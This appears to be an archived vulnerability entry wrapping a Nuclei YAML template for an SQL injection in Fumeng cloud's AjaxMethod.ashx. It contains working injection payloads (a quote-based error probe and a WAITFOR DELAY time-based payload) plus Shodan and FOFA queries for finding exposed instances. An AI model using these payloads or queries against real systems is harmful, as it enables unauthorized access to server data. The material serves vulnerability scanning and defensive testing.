---
title: 'fumengyun-sqli: Fumeng - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: fumengyun
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fumengyun-sqli.yaml
biupoc_url: https://poc.biu.life/ti/98qGE5arPxV-39HqjXE0AncCpSu4mGmfukKnnQStHWl-Qk8mH-feJtDCuWtovuO2RQ8qu9ROr1kbBg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXXX.yaml
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/fumengyun%20%20AjaxMethod.ashx%20SQL%20injection.json
- https://stack.chaitin.com/poc/detail/4853
- https://s4e.io/tools/fumeng-sql-injection
- https://github.com/emadshanab/goby-poc/blob/main/fumengyun%20%20AjaxMethod.ashx%20SQL%20injection.json
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://stack.chaitin.com/poc/detail/4861
---

# fumengyun-sqli: Fumeng - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/98qGE5arPxV-39HqjXE0AncCpSu4mGmfukKnnQStHWl-Qk8mH-feJtDCuWtovuO2RQ8qu9ROr1kbBg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：fumengyun
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Fumeng AjaxMethod.ashx file has an SQL injection vulnerability. Attackers can use this vulnerability to obtain server data.

## PoC

```yaml
id: fumengyun-sqli

info:
  name: Fumeng - SQL Injection
  author: ritikchaddha
  severity: critical
  description: |
    The Fumeng AjaxMethod.ashx file has an SQL injection vulnerability. Attackers can use this vulnerability to obtain server data.
  impact: |
    Successful exploitation could lead to unauthorized access to sensitive data.
  remediation: |
    Implement input validation and use parameterized queries to prevent SQL Injection attacks.
  reference:
    - https://github.com/emadshanab/goby-poc/blob/main/fumengyun%20%20AjaxMethod.ashx%20SQL%20injection.json
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-89
    epss-score: 0.00076
    epss-percentile: 0.31944
  metadata:
    max-request: 1
    shodan-query: title:"孚盟云 "
    fofa-query: title="孚盟云 "
  tags: time-based-sqli,fumasoft,sqli,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(response, "孚盟")'
        internal: true

  - raw:
      - |
        @timeout: 30s
        GET /Ajax/AjaxMethod.ashx?action=getEmpByname&Name=Y%27 HTTP/1.1
        Host: {{Hostname}}

      - |
        @timeout: 30s
        GET /Ajax/AjaxMethod.ashx?action=getEmpByname&Name=Y%27;WAITFOR%20DELAY%20%270:0:6%27-- HTTP/1.1
        Host: {{Hostname}}

    stop-at-first-match: true
    matchers-condition: or
    matchers:
      - type: dsl
        name: error-based
        dsl:
          - 'contains_all(response_1, "SELECT count", "System.Exception:", "WHERE upper")'
          - 'status_code_1 == 500'
        condition: and

      - type: dsl
        name: time-based
        dsl:
          - 'duration_2>=6'
          - 'len(body_2) == 1'
          - 'regex("^0$", body_2)'
          - 'contains(content_type_2, "text/plain")'
        condition: and
# digest: 4a0a0047304502204c92b90978c07baa42324899e7b19308ef002fe6286a506a5f630b168b20c790022100a4adc912b10b273414b5eb33554d8c1e8fa90367d7d48291d0508914211c1985:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fumengyun-sqli-fumeng-sql-injection.yaml`](../../pocs/2025/2025_fumengyun-sqli-fumeng-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fumengyun-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXXX.yaml
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/fumengyun%20%20AjaxMethod.ashx%20SQL%20injection.json
- https://stack.chaitin.com/poc/detail/4853
- https://s4e.io/tools/fumeng-sql-injection
- https://github.com/emadshanab/goby-poc/blob/main/fumengyun%20%20AjaxMethod.ashx%20SQL%20injection.json
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://stack.chaitin.com/poc/detail/4861
